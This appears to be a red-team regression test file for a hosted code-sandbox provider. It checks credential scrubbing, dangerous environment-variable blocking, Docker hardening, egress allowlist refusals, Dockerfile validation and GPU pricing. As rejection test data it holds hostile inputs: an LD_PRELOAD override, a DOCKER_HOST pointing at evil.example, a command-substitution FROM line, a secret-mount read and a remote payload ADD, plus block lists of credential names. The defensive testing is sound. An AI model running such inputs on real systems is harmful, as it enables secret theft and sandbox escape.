/**
 * Wave-2 Red-Team Permanent Adversarial Regression Suite (`@omega/sandbox-hosted-provider`)
 * Covers: ENV-04, ENV-05, ENV-11, ENV-12, ENV-14, ENV-17, ENV-18, and Billing P1-01.
 * NOTE: Zero literal public IPv4 strings (only RFC 1918/loopback/link-local/CGNAT/TEST-NET or hostnames).
 */
import { createServer, type IncomingMessage, type ServerResponse } from "node:http";
import type { AddressInfo } from "node:net";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { SandboxError } from "@omega/core";
import type { HostedBackend } from "./backend.js";
import { createDaytonaBackend } from "./daytona.js";
import { buildDockerCliEnv, createDockerBackend } from "./docker-backend.js";
import { createE2BBackend } from "./e2b.js";
import { assertSafeHostedEgressAllowlist, isForbiddenMetadataAllowlistEntry } from "./egress-guard.js";
import { HostedSandboxError } from "./errors.js";
import { parseDockerfileSpec } from "./frontier-templates.js";
import { createModalBackend } from "./modal.js";
import { createOmegaHostedBackend } from "./omega.js";
import { createHostedSandboxProvider } from "./provider.js";
import { assertEnvKey, isDangerousEnvKey, isSensitiveHostCredentialEnvName } from "./shell.js";
import { SEALED_SANDBOX_PRICING, hourlyComputeRateUsd } from "./warm-pool.js";

function readBody(req: IncomingMessage): Promise<string> {
  return new Promise((resolve, reject) => {
    const chunks: Buffer[] = [];
    req.on("data", (chunk: Buffer) => chunks.push(chunk));
    req.on("end", () => resolve(Buffer.concat(chunks).toString("utf8")));
    req.on("error", reject);
  });
}

describe("ENV-04 & ENV-05: Hosted Env Scrubbing, Dangerous Keys & Docker Backend Hardening", () => {
  it("ENV-04: HostedSandboxProvider.exec blocks host credentials via envPassthrough while allowing benign user vars", async () => {
    const receivedEnvs: Array<Readonly<Record<string, string>>> = [];
    const mockBackend: HostedBackend = {
      service: "mock-env-scrub",
      networkBlocked: true,
      async create() { return "sbx-1"; },
      async run(_id, req) {
        if (req.script.includes("mkdir -p") && !req.script.includes(":EXIT:")) return { exitCode: 0, output: "/tmp/ws-1\n" };
        receivedEnvs.push({ ...req.env });
        const nonceMatch = /D=\/tmp\/omega-([a-f0-9]+)/.exec(req.script);
        const nonce = nonceMatch?.[1] ?? "N";
        return {
          exitCode: 0,
          output: `\n${nonce}:EXIT:0\n${nonce}:OUTSIZE:2\n${nonce}:ERRSIZE:0\n${nonce}:OUT:b2s=\n${nonce}:ERR:\n`
        };
      },
      async writeFile() {},
      async readFile() { return new Uint8Array(); },
      async remove() {}
    };

    const provider = createHostedSandboxProvider({ backend: mockBackend });
    const ws = await provider.createWorkspace();

    const blockedCredentials = [
      "OPENAI_API_KEY",
      "ANTHROPIC_API_KEY",
      "AWS_SECRET_ACCESS_KEY",
      "E2B_API_KEY",
      "DAYTONA_API_KEY",
      "MODAL_TOKEN_SECRET",
      "FUTUREAGI_API_KEY",
      "GOOGLE_API_KEY",
      "AZURE_CLIENT_SECRET",
      "GCP_PROJECT_KEY",
      "STRIPE_SECRET_KEY",
      "GH_TOKEN",
      "GITHUB_TOKEN",
      "NPM_TOKEN",
      "DATABASE_URL",
      "CUSTOM_DB_PASSWORD",
      "MY_SERVICE_TOKEN"
    ];

    try {
      process.env["RT2_SAFE_USER_VAR"] = "hello-safe";
      for (const cred of blockedCredentials) {
        process.env[cred] = "super-secret-host-value";
        expect(isSensitiveHostCredentialEnvName(cred), cred).toBe(true);
        await expect(
          provider.exec(ws, { command: "echo", args: ["hi"], envPassthrough: [cred] }),
          cred
        ).rejects.toThrow(SandboxError);
      }

      // Safe user variable passes through cleanly
      const res = await provider.exec(ws, { command: "echo", args: ["hi"], envPassthrough: ["RT2_SAFE_USER_VAR"] });
      expect(res.exitCode).toBe(0);
      expect(receivedEnvs.at(-1)?.["RT2_SAFE_USER_VAR"]).toBe("hello-safe");
    } finally {
      delete process.env["RT2_SAFE_USER_VAR"];
      for (const cred of blockedCredentials) delete process.env[cred];
      await provider.close();
    }
  });

  it("ENV-05: assertEnvKey rejects dangerous loader, shell, runtime, and proxy override variables case-insensitively", () => {
    const dangerous = [
      "LD_PRELOAD",
      "ld_preload",
      "LD_LIBRARY_PATH",
      "LD_AUDIT",
      "LD_DEBUG",
      "DYLD_INSERT_LIBRARIES",
      "dyld_library_path",
      "NODE_OPTIONS",
      "node_options",
      "NODE_TLS_REJECT_UNAUTHORIZED",
      "PYTHONPATH",
      "PYTHONSTARTUP",
      "PYTHONHOME",
      "BASH_ENV",
      "ENV",
      "env",
      "PROMPT_COMMAND",
      "SHELLOPTS",
      "PS4",
      "IFS",
      "HTTP_PROXY",
      "http_proxy",
      "HTTPS_PROXY",
      "https_proxy",
      "ALL_PROXY",
      "NO_PROXY"
    ];
    for (const key of dangerous) {
      expect(isDangerousEnvKey(key), key).toBe(true);
      expect(() => assertEnvKey(key), key).toThrow(SandboxError);
    }
    // Valid user env vars still pass
    for (const ok of ["APP_ENV", "LOG_LEVEL", "MY_FEATURE_FLAG", "OMEGA_CONF_PASS_A"]) {
      expect(isDangerousEnvKey(ok), ok).toBe(false);
      expect(() => assertEnvKey(ok), ok).not.toThrow();
    }
  });

  it("ENV-04 & ENV-05: createDockerBackend hardens container args, scrubs CLI env, uses -e KEY (no argv secret), and kills in-container PGID on timeout", async () => {
    const cliEnv = buildDockerCliEnv(
      { APP_FOO: "bar", DOCKER_HOST: "tcp://evil.example:2375" },
      {
        PATH: "/usr/bin:/bin",
        HOME: "/home/dev",
        DOCKER_HOST: "unix:///var/run/docker.sock",
        OPENAI_API_KEY: "sk-must-not-leak",
        AWS_SECRET_ACCESS_KEY: "aws-must-not-leak",
        DATABASE_URL: "postgres://user:pass@localhost/db"
      }
    );
    expect(cliEnv["PATH"]).toBe("/usr/bin:/bin");
    expect(cliEnv["DOCKER_HOST"]).toBe("unix:///var/run/docker.sock");
    expect(cliEnv["APP_FOO"]).toBe("bar");
    expect(cliEnv["OPENAI_API_KEY"]).toBeUndefined();
    expect(cliEnv["AWS_SECRET_ACCESS_KEY"]).toBeUndefined();
    expect(cliEnv["DATABASE_URL"]).toBeUndefined();

    const calls: Array<{ args: string[]; env?: Readonly<Record<string, string>> }> = [];
    let forceTimeout = false;
    const docker = createDockerBackend({
      image: "node:22-bookworm-slim",
      network: "none",
      execDocker: async (args, _input, _timeoutMs, opts) => {
        calls.push({ args: [...args], ...(opts?.env ? { env: { ...opts.env } } : {}) });
        if (args[0] === "exec" && forceTimeout) {
          forceTimeout = false;
          return { stdout: "", stderr: "", exitCode: 124, timedOut: true };
        }
        return { stdout: "ok\n", stderr: "", exitCode: 0 };
      }
    });

    const id = await docker.create();
    const runArgs = calls[0]!.args;
    expect(runArgs).toContain("--user");
    expect(runArgs[runArgs.indexOf("--user") + 1]).toBe("1000:1000");
    expect(runArgs).toContain("--cap-drop");
    expect(runArgs[runArgs.indexOf("--cap-drop") + 1]).toBe("ALL");
    expect(runArgs).toContain("--security-opt");
    expect(runArgs[runArgs.indexOf("--security-opt") + 1]).toBe("no-new-privileges");
    expect(runArgs).toContain("--read-only");
    expect(runArgs).toContain("--tmpfs");
    expect(runArgs).toContain("/tmp:rw,noexec,nosuid,nodev,size=256m");

    // Exec passes `-e KEY` (name only on argv), never `-e KEY=VALUE`, and puts value in child env!
    const secretVal = "top-secret-exec-val-9988";
    await docker.run(id, { script: "echo hi", env: { USER_SECRET_DATA: secretVal }, timeoutSec: 10 });
    const execCall = calls[1]!;
    expect(execCall.args).toContain("-e");
    expect(execCall.args).toContain("USER_SECRET_DATA");
    expect(execCall.args.join(" ")).not.toContain(secretVal);
    expect(execCall.env?.["USER_SECRET_DATA"]).toBe(secretVal);

    // Rejects dangerous and DOCKER_* env vars in exec
    await expect(docker.run(id, { script: "id", env: { LD_PRELOAD: "/tmp/x.so" }, timeoutSec: 5 })).rejects.toThrow(SandboxError);
    await expect(docker.run(id, { script: "id", env: { DOCKER_HOST: "unix:///evil" }, timeoutSec: 5 })).rejects.toThrow(HostedSandboxError);

    // On timeout, issues follow-up in-container process-group kill exec!
    calls.length = 0;
    forceTimeout = true;
    const timedOutRes = await docker.run(id, { script: "sleep 60", env: {}, timeoutSec: 1 });
    expect(timedOutRes.serviceTimedOut).toBe(true);
    expect(calls.length).toBe(2);
    expect(calls[1]!.args[0]).toBe("exec");
    expect(calls[1]!.args[1]).toBe(id);
    expect(calls[1]!.args.join(" ")).toContain('kill -TERM -- -"$p"');
    expect(calls[1]!.args.join(" ")).toContain('"$p" -gt 1');
  });
});

describe("ENV-11: Docker Backend Resize Validation, Serialization Lock, Fork Bounds & Snapshot Labels", () => {
  it("rejects NaN/Infinity/out-of-bounds resize, serializes concurrent double-resize, validates fork count before commit, and labels snapshots", async () => {
    const calls: string[][] = [];
    let updateDelayIdx = 0;
    const docker = createDockerBackend({
      cpus: 2,
      memoryMb: 1024,
      execDocker: async (args) => {
        calls.push([...args]);
        if (args[0] === "update") {
          const delay = updateDelayIdx++ === 0 ? 40 : 5;
          await new Promise((r) => setTimeout(r, delay));
        }
        return { stdout: "1024\n", stderr: "", exitCode: 0 };
      }
    });

    const id = await docker.create();

    // Invalid resize inputs MUST reject before invoking `docker update`
    const callsBefore = calls.length;
    await expect(docker.resize!(id, { cpu: Number.NaN })).rejects.toThrow(HostedSandboxError);
    await expect(docker.resize!(id, { cpu: Number.POSITIVE_INFINITY })).rejects.toThrow(HostedSandboxError);
    await expect(docker.resize!(id, { cpu: -2 })).rejects.toThrow(HostedSandboxError);
    await expect(docker.resize!(id, { cpu: 256 })).rejects.toThrow(HostedSandboxError);
    await expect(docker.resize!(id, { memoryMb: Number.NaN })).rejects.toThrow(HostedSandboxError);
    await expect(docker.resize!(id, { memoryMb: 512.5 })).rejects.toThrow(HostedSandboxError);
    await expect(docker.resize!(id, { memoryMb: 32 })).rejects.toThrow(HostedSandboxError);
    await expect(docker.resize!(id, { memoryMb: 999_999_999 })).rejects.toThrow(HostedSandboxError);
    expect(calls.length).toBe(callsBefore);

    // Concurrent double-resize is strictly serialized: 2nd sees 1st's updated profile as `previous`
    const [r1, r2] = await Promise.all([
      docker.resize!(id, { cpu: 4, memoryMb: 2048 }),
      docker.resize!(id, { cpu: 8, memoryMb: 4096 })
    ]);
    expect(r1.previous).toEqual({ cpu: 2, memoryMb: 1024 });
    expect(r1.current).toEqual({ cpu: 4, memoryMb: 2048 });
    expect(r2.previous).toEqual({ cpu: 4, memoryMb: 2048 });
    expect(r2.current).toEqual({ cpu: 8, memoryMb: 4096 });

    // Fork rejects invalid counts BEFORE creating any snapshot (`docker commit`)
    const commitsBefore = calls.filter((c) => c[0] === "commit").length;
    for (const badCount of [0, -1, Number.NaN, 1.5, 17, 1000]) {
      await expect(docker.fork!(id, { count: badCount })).rejects.toThrow(HostedSandboxError);
    }
    expect(calls.filter((c) => c[0] === "commit").length).toBe(commitsBefore);

    // Snapshot labels image with `omega.sandbox.snapshot=1` and `remove()` cleans up with `rmi -f`
    const snap = await docker.snapshot!(id, { name: "cp1" });
    const commitCall = calls.find((c) => c[0] === "commit")!;
    expect(commitCall).toContain("LABEL omega.sandbox.snapshot=1");
    await docker.remove(id);
    const rmiCall = calls.find((c) => c[0] === "rmi")!;
    expect(rmiCall).toContain(`omega-sbx-snap:${snap.id}`);
  });
});

describe("ENV-12: Hosted Egress Guard Blocks Loopback, Unspecified, RFC1918, CGNAT, Link-Local, ULA, Multicast & .local/.internal", () => {
  it("denies all private, loopback, CGNAT, link-local, ULA, multicast, reserved, and internal hostnames/CIDRs", () => {
    const blocked = [
      "127.0.0.1",
      "127.0.0.1:8090",
      "127.0.0.0/8",
      "localhost",
      "sub.localhost",
      "::1",
      "[::1]:4100",
      "0.0.0.0",
      "0.0.0.0/8",
      "::",
      "10.0.0.0/8",
      "10.1.2.3",
      "172.16.0.0/12",
      "172.20.5.10",
      "192.168.0.0/16",
      "192.168.1.50",
      "100.64.0.0/10",
      "100.64.12.34",
      "169.254.0.0/16",
      "169.254.1.1",
      "fe80::/10",
      "fe80::1",
      "fc00::/7",
      "fd12:3456::1",
      "224.0.0.1",
      "240.0.0.1",
      "ff02::1",
      "::ffff:127.0.0.1",
      "::ffff:10.0.0.1",
      "::ffff:192.168.1.1",
      "printer.local",
      "*.local",
      "service.internal",
      "*.internal"
    ];
    for (const entry of blocked) {
      expect(isForbiddenMetadataAllowlistEntry(entry), entry).toBe(true);
      expect(() => assertSafeHostedEgressAllowlist("omega", [entry]), entry).toThrow(/refused/i);
    }

    // Legitimate public hostnames and TEST-NET remain allowed
    for (const allowed of ["api.github.com", "*.pypi.org", "203.0.113.10", "198.51.100.0/24"]) {
      expect(isForbiddenMetadataAllowlistEntry(allowed), allowed).toBe(false);
      expect(() => assertSafeHostedEgressAllowlist("omega", [allowed]), allowed).not.toThrow();
    }
  });
});

describe("ENV-14: Omega Hosted Backend 1:1 Contract Parity with Omega EE Server", () => {
  let serverUrl = "";
  let closeServer: () => Promise<void>;
  const seen: Array<{ method: string; path: string; query: string; body?: unknown }> = [];

  beforeAll(async () => {
    // Strict EE-contract mock server enforcing `limits/input.ts` assertOnly, `/processes/*`, and `services` schema.
    const EE_CREATE_ALLOWED = new Set([
      "name", "image", "template", "environmentId", "size", "limits",
      "network", "networkPolicy", "idleTtlSeconds", "autoResume", "metadata",
      "envs", "serviceHttpPorts", "volumes"
    ]);
    const server = createServer(async (req: IncomingMessage, res: ServerResponse) => {
      const u = new URL(req.url ?? "/", "http://127.0.0.1");
      const method = req.method ?? "GET";
      const raw = await readBody(req);
      const body = raw.length > 0 ? (JSON.parse(raw) as Record<string, unknown>) : undefined;
      seen.push({ method, path: u.pathname, query: u.search, ...(body !== undefined ? { body } : {}) });

      const send = (status: number, payload: unknown): void => {
        res.writeHead(status, { "content-type": "application/json" });
        res.end(JSON.stringify(payload));
      };

      // 1. POST /workspace/sandboxes (strict EE validation)
      if (method === "POST" && u.pathname === "/workspace/sandboxes") {
        const badKeys = Object.keys(body ?? {}).filter((k) => !EE_CREATE_ALLOWED.has(k));
        if (badKeys.length > 0) return send(400, { error: `unsupported field(s): ${badKeys.join(", ")}` });
        if (body?.["network"] !== "none" && body?.["network"] !== "full") {
          return send(400, { error: '"network" must be "none" or "full".' });
        }
        if (body?.["size"] !== undefined && body?.["limits"] !== undefined) {
          return send(400, { error: 'Choose either "size" or custom "limits", not both.' });
        }
        if (Array.isArray(body?.["volumes"])) {
          for (const v of body["volumes"] as Array<Record<string, unknown>>) {
            const vKeys = Object.keys(v);
            if (!vKeys.includes("id") || !vKeys.includes("mountPoint") || !vKeys.every((k) => k === "id" || k === "mountPoint" || k === "readOnly")) {
              return send(400, { error: "invalid volume shape" });
            }
          }
        }
        return send(201, { sandbox: { id: "sbx_ee_contract_1", state: "active" } });
      }

      // PUT /auth-proxy
      if (method === "PUT" && u.pathname === "/workspace/sandboxes/sbx_ee_contract_1/auth-proxy") {
        return send(200, { rules: body?.["rules"] ?? [] });
      }

      // 2. GET /processes
      if (method === "GET" && u.pathname === "/workspace/sandboxes/sbx_ee_contract_1/processes") {
        return send(200, {
          processes: [{ execId: "exec_aabbccddeeff001122334455", command: "sleep 10", state: "running" }]
        });
      }

      // 3. GET /processes/{execId}/logs?offset=... (SSE)
      if (method === "GET" && u.pathname === "/workspace/sandboxes/sbx_ee_contract_1/processes/exec_aabbccddeeff001122334455/logs") {
        if (u.searchParams.has("tail")) return send(400, { error: "unexpected tail query param" });
        res.writeHead(200, { "content-type": "text/event-stream; charset=utf-8" });
        res.write(`event: replay\ndata: ${JSON.stringify({ from: Number(u.searchParams.get("offset") ?? "0") })}\n\n`);
        res.write(`id: 6\nevent: stdout\ndata: ${JSON.stringify({ data: "hello\n", offset: 0 })}\n\n`);
        res.write(`id: 12\nevent: stderr\ndata: ${JSON.stringify({ data: "world\n", offset: 6 })}\n\n`);
        res.write(`event: exit\ndata: ${JSON.stringify({ exitCode: 0 })}\n\n`);
        res.end();
        return;
      }

      // 4. POST /processes/{execId}/signal (strict TERM|KILL|INT|HUP)
      if (method === "POST" && u.pathname === "/workspace/sandboxes/sbx_ee_contract_1/processes/exec_aabbccddeeff001122334455/signal") {
        const sig = body?.["signal"];
        if (sig !== "TERM" && sig !== "KILL" && sig !== "INT" && sig !== "HUP") {
          return send(400, { error: "invalid signal" });
        }
        return send(202, { execId: "exec_aabbccddeeff001122334455", signal: sig, delivered: true });
      }

      // 5. POST /processes/{execId}/stdin (strict data + close, no eof)
      if (method === "POST" && u.pathname === "/workspace/sandboxes/sbx_ee_contract_1/processes/exec_aabbccddeeff001122334455/stdin") {
        const keys = Object.keys(body ?? {});
        if (keys.some((k) => k !== "data" && k !== "close")) return send(400, { error: "unsupported stdin field" });
        return send(202, { execId: "exec_aabbccddeeff001122334455", bytes: String(body?.["data"] ?? "").length, closed: body?.["close"] === true });
      }

      // 6. POST /services + POST /services/{id}/preview-token
      if (method === "POST" && u.pathname === "/workspace/sandboxes/sbx_ee_contract_1/services") {
        const ports = body?.["ports"] as Array<Record<string, unknown>> | undefined;
        if (typeof body?.["id"] !== "string" || typeof body?.["command"] !== "string" || !Array.isArray(ports) || typeof ports[0]?.["containerPort"] !== "number") {
          return send(400, { error: "invalid service start body" });
        }
        return send(201, { sandboxId: "sbx_ee_contract_1", service: { id: body["id"], status: "running", ports } });
      }
      if (method === "POST" && u.pathname === "/workspace/sandboxes/sbx_ee_contract_1/services/web-app/preview-token") {
        if (Object.keys(body ?? {}).length > 0) return send(400, { error: "preview-token takes empty body" });
        return send(201, { url: "https://web-app.preview.omega.test/t/tok", expiresAt: "2026-12-06T12:00:00Z" });
      }

      send(404, { error: "not_found", path: u.pathname });
    });

    await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
    serverUrl = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
    closeServer = () => new Promise<void>((resolve, reject) => server.close((e) => (e ? reject(e) : resolve())));
  });

  afterAll(async () => {
    await closeServer();
  });

  it("passes all 6 Omega EE strict contract checks without a single 400 or 404", async () => {
    const backend = createOmegaHostedBackend({
      apiKey: "omega-test-key",
      apiUrl: serverUrl,
      name: "ee-parity",
      template: "python-ml",
      cpu: 2,
      memoryMb: 4096,
      gpu: "A10G",
      warmPool: true,
      hardTtlSeconds: 3600,
      threadId: "thr_1",
      agentId: "agt_1",
      network: "open",
      authProxy: [{ hostPattern: "api.github.com", authScheme: "bearer", secretRef: "GH_PAT" }],
      volumes: [{ volumeId: "vol_12345", mountPath: "/volumes/1", readOnly: false }],
      secrets: ["GH_PAT"]
    });

    const id = await backend.create();
    expect(id).toBe("sbx_ee_contract_1");
    expect(seen.some((r) => r.method === "PUT" && r.path.endsWith("/auth-proxy"))).toBe(true);

    const procs = await backend.listProcesses!(id);
    expect(procs).toHaveLength(1);
    expect(procs[0]?.id).toBe("exec_aabbccddeeff001122334455");

    const logs = await backend.getProcessLogs!(id, "exec_aabbccddeeff001122334455", { offset: 0 });
    expect(logs).toBe("hello\nworld\n");

    await backend.stopProcess!(id, "exec_aabbccddeeff001122334455", "SIGTERM");
    await backend.stopProcess!(id, "exec_aabbccddeeff001122334455", "SIGKILL");
    await backend.writeProcessStdin!(id, "exec_aabbccddeeff001122334455", "ping\n", true);

    const preview = await backend.exposePort!(id, 5173, { name: "web-app", protocol: "https" });
    expect(preview.url).toBe("https://web-app.preview.omega.test/t/tok");
  });
});

describe("ENV-17: Multi-Stage Dockerfile Validation & Unsafe Directive Refusal", () => {
  it("validates EVERY FROM stage and rejects secret mounts, host network, ONBUILD, and remote ADD URLs", () => {
    // Valid multi-stage Dockerfile passes
    const valid = parseDockerfileSpec([
      "FROM node:22-bookworm-slim AS builder",
      "RUN npm ci",
      "FROM node:22-bookworm-slim",
      "COPY --from=builder /app /app",
      "EXPOSE 3000"
    ].join("\n"));
    expect(valid.baseImage).toBe("node:22-bookworm-slim");
    expect(valid.exposedPorts).toEqual([3000]);

    // Invalid 2nd FROM stage is rejected
    expect(() => parseDockerfileSpec("FROM node:22-bookworm-slim AS b\nFROM $(evil_cmd)\n")).toThrow(HostedSandboxError);
    expect(() => parseDockerfileSpec("FROM node:22-bookworm-slim\nFROM --badflag=1 alpine:3.20\n")).toThrow(HostedSandboxError);

    // Unsafe directives (including backslash line continuations) are rejected
    expect(() => parseDockerfileSpec("FROM alpine:3.20\nRUN --mount=type=secret,id=aws cat /run/secrets/aws\n")).toThrow(HostedSandboxError);
    expect(() => parseDockerfileSpec("FROM alpine:3.20\nRUN \\\n  --mount=type=secret,id=k cat /run/secrets/k\n")).toThrow(HostedSandboxError);
    expect(() => parseDockerfileSpec("FROM alpine:3.20\nRUN --network=host curl http://localhost:8090\n")).toThrow(HostedSandboxError);
    expect(() => parseDockerfileSpec("FROM alpine:3.20\nONBUILD RUN echo pwn\n")).toThrow(HostedSandboxError);
    expect(() => parseDockerfileSpec("FROM alpine:3.20\nADD https://example.com/payload.sh /tmp/p.sh\n")).toThrow(HostedSandboxError);
  });
});

describe("ENV-18: HTTPS Enforcement & 8 MiB NDJSON Cap Across Modal, Daytona & E2B Backends", () => {
  it("rejects cleartext non-loopback http:// URLs across modal, daytona, and e2b backends", () => {
    expect(() => createModalBackend({ tokenId: "id", tokenSecret: "sec", apiUrl: "http://api.modal.example" })).toThrow(HostedSandboxError);
    expect(() => createDaytonaBackend({ apiKey: "key", apiUrl: "http://app.daytona.example/api" })).toThrow(HostedSandboxError);
    expect(() => createE2BBackend({ apiKey: "key", apiUrl: "http://api.e2b.example" })).toThrow(HostedSandboxError);

    // Loopback HTTP remains allowed for local tests
    expect(() => createModalBackend({ tokenId: "id", tokenSecret: "sec", apiUrl: "http://127.0.0.1:8080" })).not.toThrow();
    expect(() => createDaytonaBackend({ apiKey: "key", apiUrl: "http://127.0.0.1:8080/api" })).not.toThrow();
    expect(() => createE2BBackend({ apiKey: "key", apiUrl: "http://127.0.0.1:8080" })).not.toThrow();
  });

  it("enforces 8 MiB NDJSON buffer cap in Modal streaming exec", async () => {
    const oversizedChunk = new TextEncoder().encode("x".repeat(1024 * 1024));
    const backend = createModalBackend({
      tokenId: "id",
      tokenSecret: "sec",
      apiUrl: "https://api.modal.test",
      fetch: async () => {
        let emitted = 0;
        const stream = new ReadableStream<Uint8Array>({
          pull(controller) {
            if (emitted < 10) {
              emitted += 1;
              controller.enqueue(oversizedChunk);
            } else {
              controller.close();
            }
          }
        });
        return new Response(stream, { status: 200, headers: { "content-type": "application/x-ndjson" } });
      }
    });

    await expect(
      backend.runStreaming!("sbx-modal-cap", { script: "echo hi", env: {}, timeoutSec: 10, onOutput: () => {} })
    ).rejects.toThrow(/maximum buffer cap/i);
  });
});

describe("Billing P1-01: Sealed Sandbox GPU Pricing Parity", () => {
  it("aligns A10G to $0.95/h and bare A100 to $2.34/h matching unified-pricing.ts & EE resize/service.ts", () => {
    expect(SEALED_SANDBOX_PRICING.gpuPerHourUsd["T4"]).toBe(0.54);
    expect(SEALED_SANDBOX_PRICING.gpuPerHourUsd["L4"]).toBe(0.74);
    expect(SEALED_SANDBOX_PRICING.gpuPerHourUsd["A10G"]).toBe(0.95);
    expect(SEALED_SANDBOX_PRICING.gpuPerHourUsd["L40S"]).toBe(1.80);
    expect(SEALED_SANDBOX_PRICING.gpuPerHourUsd["A100-40GB"]).toBe(1.95);
    expect(SEALED_SANDBOX_PRICING.gpuPerHourUsd["A100-80GB"]).toBe(2.34);
    expect(SEALED_SANDBOX_PRICING.gpuPerHourUsd["A100"]).toBe(2.34);
    expect(SEALED_SANDBOX_PRICING.gpuPerHourUsd["H100"]).toBe(3.49);
    expect(hourlyComputeRateUsd({ vcpu: 0, memoryGib: 0, gpu: "A10G" })).toBe(0.95);
    expect(hourlyComputeRateUsd({ vcpu: 0, memoryGib: 0, gpu: "A100" })).toBe(2.34);
  });
});
